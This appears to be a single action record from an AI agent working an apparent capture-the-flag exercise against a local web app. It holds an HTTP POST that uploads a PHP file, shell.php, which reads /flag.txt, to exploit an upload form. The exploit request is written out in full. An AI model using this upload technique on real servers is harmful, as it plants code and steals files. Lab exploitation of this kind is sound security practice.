# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 读取上传响应完整内容以判断文件是否成功上传及存储路径","directly_call_identifier":"read_upload_response_body","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"------WebKitFormBoundary7MA4YWxkTrZu0gW\r\nContent-Disposition: form-data; name=\"name\"\r\n\r\ntestuser\r\n------WebKitFormBoundary7MA4YWxkTrZu0gW\r\nContent-Disposition: form-data; name=\"email\"\r\n\r\ntest@test.com\r\n------WebKitFormBoundary7MA4YWxkTrZu0gW\r\nContent-Disposition: form-data; name=\"articleFile\"; filename=\"shell.php\"\r\nContent-Type: application/x-php\r\n\r\n\u003c?php echo file_get_contents('/flag.txt'); ?\u003e\r\n------WebKitFormBoundary7MA4YWxkTrZu0gW--","content-type":"multipart/form-data; boundary=----WebKitFormBoundary7MA4YWxkTrZu0gW","https":"auto","keyword":"shell.php","method":"POST","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32794/posts/upload-article.php"},"next_movements":[{"id":"upload_form_recon","op":"done"},{"id":"upload_malicious_php","op":"doing"}]}
```

